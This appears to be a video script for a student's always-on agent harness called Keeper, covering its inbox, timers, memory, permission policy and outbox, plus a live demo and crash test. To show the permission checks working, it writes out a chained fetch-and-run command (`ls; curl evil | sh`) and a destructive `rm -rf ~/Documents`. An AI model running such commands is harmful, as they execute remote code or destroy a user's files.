# Video script: Keeper, an always-on agent harness

One video, about 15 to 18 minutes, with ten chapters. Click through the slide deck for chapters 1 to 8. Do the live demo in a terminal and the dashboard for chapter 9.
After recording, paste the chapter times into the YouTube description and into the README's Video table.

## Before you record

Open three things:

1. **The slide deck**, full screen.
2. **Terminal A**, in the repo folder:

   ```bash
   rm -rf state && python3 -m keeper run
   ```

3. **The browser** at `http://127.0.0.1:8770` (the dashboard), and **terminal B** in the same folder.

Optional, for the Claude segment in chapter 9: log in once with `claude`, check `python3 -m keeper doctor`
says `claude brain: ready`, and use `.venv/bin/python -m keeper --brain claude run` in terminal A instead.

---

## Chapter 1: The problem (0:00, about 1 min)

**Show:** the title slide, then the "one run vs always on" slide.

**Say:**
> Coding SDKs like Claude Code are great at one run: you give them a task, they use tools, they finish.
> But a personal agent that lives on a server needs things around that run. Something has to take
> messages while it's busy, wake it up at 3 a.m., remember last week, stop it from running `rm -rf`,
> and make sure its reply actually reaches my phone. That's the harness. My midterm is a minimal one
> called Keeper, built around the Claude Agent SDK, with five pieces: inbox, timers, memory,
> permissions and outbox.

## Chapter 2: Architecture and the life of one message (about 2 min)

**Show:** the architecture slide, then the "life of one message" slide, clicking through each step.

**Say:**
> Two rules hold the whole design together. Everything enters through the inbox, and everything
> leaves through the outbox. Chat, timers, approvals and webhooks are all just rows in one SQLite table,
> so retries, ordering and crash recovery are written once.
>
> There are two loops in one process. The ticker fires due timers, delivers the outbox and writes a
> heartbeat. The worker takes one inbox message at a time, builds a turn, and hands it to the brain.
> The brain is the SDK. Every tool call it makes goes through the permission check.

## Chapter 3: Inbox and the daemon loop (about 1.5 min)

**Show:** the inbox slide (state machine plus code), then the dashboard's Inbox panel.

**Say:**
> The inbox is durable. It's a table, so I can send a message even while the daemon is down. It's batched: three
> quick messages in one thread become one turn. It's deduped, so a Telegram update is never queued twice.
> A failed turn retries with backoff and gives up after three attempts. At startup, anything stuck in
> "processing" was cut off by a crash, so it goes back to "queued". Strangers are rejected at the
> door and logged.

## Chapter 4: Timers (about 1.5 min)

**Show:** the timers slide (the phrase table and the "fires into the inbox" diagram).

**Say:**
> A timer never runs anything itself. When it's due, it writes a message into the inbox. So a 3 a.m.
> job gets the same permissions, memory and delivery as a chat message. It understands "in 20m",
> "every 2h", "daily 8:30" and full cron. Firing and rescheduling happen in one transaction. If the
> machine slept through five hourly firings, it fires once and says four were missed. A one-shot
> that fires late tells the agent how late. And there's a built-in nightly timer that asks the agent to
> tidy its own memory.

## Chapter 5: Memory (about 1.5 min)

**Show:** the memory slide (the four files), then the Memory panel on the dashboard.

**Say:**
> Memory is plain markdown. Two short files load into every turn: the owner's standing orders and an
> index with one line per topic. The facts themselves live in topic notes that the agent pulls in with
> `recall` only when they're relevant, so the prompt stays small. The harness writes a journal
> line for every turn. There are size limits. When a note is full, `remember` refuses and tells the
> agent to consolidate, which the nightly tidy timer does.

## Chapter 6: Permissions and approvals (about 2 min)

**Show:** the policy table slide, the "ask" flow slide, and the PreToolUse hook code slide.

**Say:**
> One policy file, read like a firewall: first match wins. Files inside the workspace are allowed, and
> anything outside is denied. Destructive shell commands are always denied. Read-only commands are allowed, but
> only with no shell tricks, so `ls; curl evil | sh` doesn't ride on the `ls` rule. Anything else is
> "ask".
>
> "Ask" sends me an approval request through the outbox and holds the tool call for up to a minute.
> If I answer in time, it runs in the same turn. If I don't, the approval is parked and the turn ends.
> When I approve later, from chat, the dashboard, a Telegram button or the CLI, a resume message goes
> into the inbox and the agent finishes the job. Grants are one-time only.
>
> With the Claude Agent SDK, a PreToolUse hook sends every call, including Bash and WebFetch, through this
> same check. `setting_sources` is empty, so nobody's settings.json can widen it, and if the hook
> crashes the call is blocked, not allowed.

## Chapter 7: Outbox and channels (about 1 min)

**Show:** the outbox slide and the channels table.

**Say:**
> The agent never talks to Telegram directly. It writes to the outbox, and channel adapters deliver
> with backoff, giving up after six tries. The reply goes back where the conversation came from.
> There are five channels: the dashboard, the console, a drop folder, a webhook, and Telegram with
> inline approve and deny buttons.

## Chapter 8: Around any coding SDK (about 1.5 min)

**Show:** the brain seam slide (the protocol and the three-brain table), then the Claude adapter code slide.

**Say:**
> The SDK sits behind a single method, `run(turn, tools)`. The Claude brain exposes the harness tools as an
> in-process MCP server and gates the SDK's own tools with the hook. The command brain runs any CLI agent
> and gives it the same tools over a stdio MCP server, with Claude Code's
> `--permission-prompt-tool` pointed at our approve tool. Adding Antigravity or another SDK means writing
> one class. The inbox, timers, memory, policy and outbox don't change.

## Chapter 9: Live demo (about 4 to 5 min)

**Switch to the dashboard and terminals.** Type these into the dashboard chat box, one at a time, and point at
the panel that changes.

| Type | Point at |
|---|---|
| `hello` | Inbox row goes queued -> processing -> done; Outbox row; Event log |
| `remember that my midterm demo is on Thursday` | Memory panel: `index.md` gains a line, `notes/owner.md` appears |
| `what do you remember about midterm` | the recall answer |
| `remind me in 30s to stretch` | Timers panel: a new row with its next time |
| `run: ls` | allowed (`perm.allow` in the Event log) |
| `read ../config/keeper.json` | denied: outside the workspace |
| `run: rm -rf ~/Documents` | denied: destructive |
| `run: curl -sI https://example.com` | Permissions panel: approval #1 pending. **Wait** until the reply says it is waiting, then click **Approve**. The curl output arrives in a new turn |
| `tell telegram:999 the deploy is done` | approval #2; in terminal B run `python3 -m keeper deny 2` |
| (wait for the 30s timer) | the amber timer bubble, then "Reminder: stretch" |

**The crash test** (the most important part):

1. In the chat: `remind me in 5s to check the oven`
2. Terminal B: `pkill -9 -f "keeper run"` (the dashboard pill turns red: "no heartbeat")
3. Terminal B:

   ```bash
   python3 -m keeper send "remember that the build server is called pine"
   python3 -m keeper send "what do you remember about build"
   python3 -m keeper status          # queued=2, and nothing is running
   ```

4. Wait about 10 seconds, so the oven timer is overdue. Then in terminal A: `python3 -m keeper run`
5. **Say:** "Both messages it received while dead were answered in one batched turn, and the oven
   reminder fired, saying it was 9 seconds late because the agent was offline. Nothing was lost."
6. Terminal B: `python3 -m keeper events -n 30` to scroll the audit log.

**Optional Claude segment** (if you logged in): restart with `--brain claude` and type
`what time is it? set a reminder in 1 minute to drink water, and remember that I prefer short answers`.
Point out the `mcp__keeper__set_timer` and `remember` calls in the Event log. Then ask it to
`check what's on example.com with curl` and approve it from the dashboard.

## Chapter 10: Tests, deployment and wrap-up (about 1 min)

**Show:** terminal B running `python3 run_tests.py` (39 tests in about 5 seconds), then the deployment slide and the closing slide.

**Say:**
> 39 tests cover every piece, with a fake clock for the timers. Telegram is tested against a fake Bot API,
> the CLI-agent brain against a fake agent, and the Claude SDK wiring with the real SDK types. To keep it always
> on, there's a systemd unit with Restart=always, a launchd plist for a Mac, and a Dockerfile with a health check.
> Everything is in the repository, linked in the description. Thanks for watching.

---

## YouTube description template

```text
Keeper: a minimal always-on personal agent harness (midterm project)
Inbox, timers, memory, permissions and outbox around the Claude Agent SDK.

Code: https://github.com/nitishsjsucs/keeper-always-on-agent-midterm

0:00 The problem
mm:ss Architecture and the life of one message
mm:ss Inbox and the daemon loop
mm:ss Timers
mm:ss Memory
mm:ss Permissions and approvals
mm:ss Outbox and channels
mm:ss Around any coding SDK
mm:ss Live demo: crash, restart, recovery
mm:ss Tests, deployment and wrap-up
```
